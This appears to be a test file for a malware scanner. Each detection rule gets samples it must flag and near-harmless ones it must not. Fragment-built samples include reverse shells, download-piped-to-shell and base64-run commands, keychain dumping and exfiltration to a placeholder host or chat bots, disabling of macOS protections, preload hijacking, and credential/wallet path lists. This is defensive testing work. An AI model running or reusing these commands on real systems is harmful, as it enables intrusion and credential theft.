// Every check the scanner has, each with something it must find and something close to it that it must not.
// The last test fails when a check is added without both. What is left to find is text built from pieces, never run.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const E = require('../lib/scan/engine.js');
const { EICAR, zip, tar, machO, elf } = require('./scan-fixtures.js');
const { ROOT } = require('./helpers.js');

const B = E.bundled();
const found = ([data, name = 'a.sh']) => E.scanBuffer(Buffer.from(data), { name }, B).findings.map((f) => f.rule);
const j = (...parts) => parts.join(''), sh = (...parts) => `#!/bin/sh\n${j(...parts)}\n`;
const X = 'http://203.0.113.9/x', BOT = j('https://api.tele', 'gram.org/bot1:x/send', 'Document'), KC = j('security find-', 'generic-password -s app -w');
const nest = (n) => { let z = zip([{ name: 'a.txt', data: 'hi' }]); for (let i = 1; i < n; i++) z = zip([{ name: 'in.zip', data: z }]); return z; };

// rule: { yes: [what it must find], no: [the nearest harmless things] }; each is [contents, name]
const CASES = {
  EICAR_Test_File: { yes: [[EICAR, 'e.com']], no: [[EICAR.slice(0, 40), 'e.com'], [`about the test file: ${EICAR}`, 'notes.txt']] },
  Password_Prompt_Phishing: { yes: [[sh('osascript -e \'display ', 'dialog "Password" with hidden ', 'answer\'')], [machO(j('display ', 'dialog "x" with hidden ', 'answer')), 'helper']], no: [[sh('osascript -e \'display ', 'dialog "Build finished"\'')], [sh('read -s -p "Password: " p')]] },
  Download_Piped_To_Shell: { yes: [[sh('curl -fsSL ', X, ' | ', 'bash')], [sh('wget -qO- ', X, ' | sudo ', 'sh')]], no: [[sh('curl -fsSL ', X, ' -o a.tgz')], [sh('curl -s ', X, ' | jq .name')], [sh('curl -s ', X, ' | shasum -a 256')]] },
  Base64_Decoded_And_Run: { yes: [[sh('bash -c "$(echo ZWNobyBoaQ== | base64 ', '-d)"')], [sh('echo ZWNobyBoaQ== | base64 ', '-d | sh')], [sh('eval "$(echo ZWNobyBoaQ== | base64 ', '--decode)"')]], no: [[sh('echo "$CERT" | base64 ', '-d > cert.pem')], [sh('base64 logo.png | pbcopy')]] },
  Reverse_Shell: { yes: [[sh('nc 198.51.100.7 4444 -', 'e /bin/', 'sh')], [sh('nc -', 'e /bin/', 'sh 198.51.100.7 4444')], [sh('bash -i >& /dev/', 'tcp/198.51.100.7/4444 0>&1')], [j('import socket,os,pty\ns=socket.', 'socket()\nos.', 'dup2(s.fileno(),0)\npty.', 'spawn("/bin/sh")\n'), 'x.py']], no: [[sh('nc -z localhost 5432')], [sh('nc 10.0.0.5 80 < request.txt; cat -e /bin/', 'sh')], [j('import socket\ns=socket.', 'socket()\ns.connect(("localhost",80))\n'), 'x.py']] },
  Security_Protection_Disabled: { yes: [[sh('defaults write com.apple.Launch', 'Services LSQuar', 'antine -bool false')], [sh('sudo spctl ', '--master-disable')], [sh('csrutil ', 'disable')]], no: [[sh('spctl --status')], [sh('csrutil status')]] },
  Quarantine_Flag_Removed: { yes: [[sh('xattr ', '-d com.apple.quarantine Tool.app')], [sh('xattr ', '-cr Tool.app')]], no: [[sh('xattr -l Tool.app')], [sh('xattr -p com.apple.quarantine Tool.app')]] },
  Keychain_Dump: { yes: [[sh('security ', 'dump-keychain -d login.keychain')], [j('import chain', 'breaker\n'), 'x.py']], no: [[sh('security list-keychains')], [sh(KC)]] },
  Keychain_Read_And_Send: { yes: [[sh('P=$(', KC, ')\ncurl ', '-d "$P" ', X)]], no: [[sh('P=$(', KC, ')\n./deploy "$P"')], [sh('curl ', '-d a=1 ', X)]] },
  Credential_Store_Collector: { yes: [...['Electrum' + '/wallets', 'nkbihfbeogaea' + 'oehlefnkodbefgpgknn', 'Coin' + 'omi', 'atomic/Local' + ' Storage', 'Telegram Desktop' + '/tdata'].map((w) => [machO(['Web' + ' Data', 'cookies' + '.sqlite', 'key4' + '.db', w].join('\0')), 'svc']), [machO(['login' + '.keychain', 'Web' + ' Data', 'key4' + '.db', 'exodus' + '.wallet'].join('\0')), 'svc'], [machO(['Login' + ' Data', '/Coo' + 'kies', 'logins' + '.json', 'exodus' + '.wallet'].join('\0')), 'svc']], no: [[machO(['Login' + ' Data', '/Coo' + 'kies', 'logins' + '.json'].join('\0')), 'browser-import'], [machO('exodus' + '.wallet'), 'wallet']] },
  Exfiltration_To_Chat_Bot: { yes: [[j('import zip', 'file\nzip', 'file.ZipFile("a.zip","w")\npost("', BOT, '")\n'), 'x.py'], [sh('zip -r a.zip docs\ncurl -F document=@a.zip ', BOT)], [sh('ditto -c -k docs a.zip\ncurl -F f=@a.zip https://dis', 'cord.com/api/webhooks/1/x')]], no: [[sh('curl -d text=done https://api.tele', 'gram.org/bot1:x/sendMessage')], [sh('zip -r a.zip docs\nscp a.zip backup:')]] },
  Coin_Miner: { yes: [[machO(j('stra', 'tum+ssl://pool.example:3333')), 'svc'], [machO(j('stra', 'tum+tls://pool.example:3333')), 'svc'], [elf(j('rand', 'omx --donate', '-level 1')), 'kworkerd'], [machO(j('stra', 'tum+tcp://pool.example:3333')), 'svc'], [elf(j('xm', 'rig --donate', '-level 1')), 'kworkerd']], no: [[machO(j('uses rand', 'omx for proofs')), 'node'], [machO(j('stra', 'tum: tcp:// pools')), 'geology']] },
  Launch_Agent_Planted_By_Download: { yes: [[sh('curl -o a.plist ', X, '\ncp a.plist ~/Library/Launch', 'Agents/\nlaunch', 'ctl load a.plist')]], no: [[sh('cp my.plist ~/Library/Launch', 'Agents/\nlaunch', 'ctl load my.plist')], [sh('curl -o a.plist ', X)]] },
  Admin_Shell_From_AppleScript: { yes: [[j('do shell ', 'script "curl ', X, ' -o /tmp/a" with administrator ', 'privileges'), 'i.applescript']], no: [[j('do shell ', 'script "softwareupdate -l" with administrator ', 'privileges'), 'i.applescript'], [j('do shell ', 'script "curl ', X, '"'), 'i.applescript']] },
  Linux_Preload_Hijack: { yes: [[sh('echo /tmp/x.so >> /etc/ld.so', '.preload')], [sh('echo /tmp/x.so | sudo tee -a /etc/ld.so', '.preload')]], no: [[sh('cat /etc/ld.so', '.preload')], [sh('echo /opt/lib >> /etc/ld.so.conf')]] },
  // checks written in code (lib/scan/engine.js)
  Known_Bad_Hash: { yes: [[EICAR, 'e.com']], no: [[EICAR + ' ', 'e.com']] },
  Misleading_Name: { yes: [[machO(), 'invoice.pdf.app'], [sh('true'), 'photo\u202egpj.command']], no: [[sh('true'), 'backup.tar.gz'], [sh('true'), 'v1.2.install.sh']] },
  Archive_Too_Deep: { yes: [[nest(4), 'a.zip']], no: [[nest(3), 'a.zip']] },
  Archive_Path_Escape: { yes: [[zip([{ name: '../../.zshrc', data: 'x' }]), 'a.zip']], no: [[zip([{ name: 'a..b/c.txt', data: 'x' }]), 'a.zip']] },
  Archive_Link_To_Sensitive: { yes: [[tar([{ name: 'k', type: '2', link: '/Users/me/.ssh/id_rsa' }]), 'a.tar']], no: [[tar([{ name: 'k', type: '2', link: './lib/x' }]), 'a.tar']] },
  Archive_Bomb: { yes: [[zip([{ name: 'big', data: Buffer.alloc(20 << 20) }]), 'a.zip']], no: [[zip([{ name: 'small', data: Buffer.alloc(200 << 10) }]), 'a.zip']] },
  Encrypted_Program_In_Archive: { yes: [[zip([{ name: 'setup.command', data: 'x', encrypted: true }]), 'a.zip']], no: [[zip([{ name: 'photo.jpg', data: 'x', encrypted: true }]), 'a.zip'], [zip([{ name: 'setup.command', data: 'x' }]), 'a.zip']] },
};
// checks that need the system (server.js): found and not found in test/scan-server.test.js, "system checks"
const IN_SERVER = ['Unsigned_Downloaded_Program', 'Signature_Broken', 'Impersonates_Known_App', 'Unsigned_Downloaded_Installer', 'Could_Not_Scan'];

for (const [rule, { yes, no }] of Object.entries(CASES)) test(`${rule}: finds what it is for, not what is close to it`, () => {
  assert.ok(yes.length && no.length);
  yes.forEach((c, i) => assert.ok(found(c).includes(rule), `must find #${i + 1}, found: ${found(c)}`));
  no.forEach((c, i) => assert.ok(!found(c).includes(rule), `must not flag #${i + 1}`));
});

test('no check exists without a test of both kinds', () => {
  const files = [...fs.readdirSync(path.join(ROOT, 'lib/scan')).filter((f) => f.endsWith('.js')).map((f) => `lib/scan/${f}`), 'server.js'];
  const src = files.map((f) => fs.readFileSync(path.join(ROOT, f), 'utf8')).join('\n');
  const inCode = [...src.matchAll(/\brule:\s*(['"`])([A-Z]\w+)\1/g)].map((m) => m[2]);
  const server = fs.readFileSync(path.join(ROOT, 'test/scan-server.test.js'), 'utf8');
  for (const r of IN_SERVER) assert.ok(server.includes(r), `${r} has no test in scan-server.test.js`);
  const all = [...new Set([...B.rules.rules.map((r) => r.name), ...inCode])].sort();
  assert.deepStrictEqual(all, [...Object.keys(CASES), ...IN_SERVER].sort());
});

test('a file that was only checked in part says so', () => {
  const partly = (data, name, limits) => E.scanBuffer(Buffer.from(data), { name }, { ...B, limits }).partly;
  const pad = (...bytes) => Buffer.concat([Buffer.from(bytes), Buffer.alloc(600)]), dmg = Buffer.alloc(1024); dmg.write('koly', 512);
  for (const [d, n] of [[pad(0x42, 0x5a, 0x68), 'a.bz2'], [pad(0xfd, 0x37, 0x7a, 0x58, 0x5a, 0), 'a.xz'], [pad(0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c), 'a.7z'], [dmg, 'a.dmg']]) assert.strictEqual(partly(d, n), 'closed', n);
  assert.strictEqual(partly(zip([{ name: 'in.7z', data: pad(0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c) }]), 'a.zip'), 'inside', 'one it cannot open, inside one it can');
  assert.strictEqual(partly(zip([{ name: 'p.jpg', data: 'x', encrypted: true }]), 'a.zip'), 'inside');
  assert.strictEqual(partly(zip([{ name: 'a', data: 'x' }]).subarray(0, 40), 'a.zip'), 'inside', 'damaged');
  assert.strictEqual(partly(nest(4), 'a.zip'), 'inside', 'too deep');
  assert.strictEqual(partly(machO('x'.repeat(5000)), 'big', { maxRules: 1000 }), 'big');
  for (const [d, n] of [[sh('true'), 'a.sh'], [zip([{ name: 'a', data: 'x' }]), 'a.zip'], [machO('x'), 'm']]) assert.strictEqual(partly(d, n), undefined, n);
});

test('archives it cannot open, and contents it cannot reach, are said', () => {
  const partly = (data, name) => E.scanBuffer(Buffer.from(data), { name }, B).partly, pad = (s, n = 600) => Buffer.concat([Buffer.from(s, 'latin1'), Buffer.alloc(n)]);
  const iso = Buffer.alloc(40000); iso.write('CD001', 32769);
  for (const [d, n] of [[pad('Rar!\x1a\x07\x01\0'), 'a.rar'], [pad('\x28\xb5\x2f\xfd'), 'a.zst'], [pad('MSCF\0\0\0\0'), 'a.cab'], [pad('!<arch>\ndebian-binary   '), 'a.deb'], [pad('pbzx'), 'Payload'], [iso, 'a.iso']]) assert.strictEqual(partly(d, n), 'closed', n);
  assert.strictEqual(partly(pad('!<arch>\n#1/20'), 'lib.a'), undefined, 'a code library is not an installer');
  const z = zip([{ name: 'e.com', data: EICAR }]);
  assert.strictEqual(partly(Buffer.concat([Buffer.from(sh('exit 0')), z]), 'run.sh'), 'inside', 'a zip behind a script');
  const none = Buffer.from(z); none.writeUInt16LE(0, none.length - 12); assert.ok(found([none, 'a.zip']).includes('EICAR_Test_File'), 'a zip that says it is empty');
  assert.strictEqual(partly(tar([{ name: 's', type: 'S', data: 'x' }]), 'a.tar'), 'inside', 'an entry of a kind it cannot read');
});

test('every pattern in every rule is used by one of the examples it must find', () => {
  const Y = require('../lib/scan/yara.js');
  for (const r of B.rules.rules) {
    const seen = new Set();
    for (const [d] of CASES[r.name].yes) for (const h of Y.match(B.rules, Buffer.from(d), { filesize: d.length })) if (h.rule === r.name) for (const x of h.strings) seen.add(x.id);
    assert.deepStrictEqual([...r.strings.keys()].filter((k) => !seen.has(k)), [], r.name);
  }
});
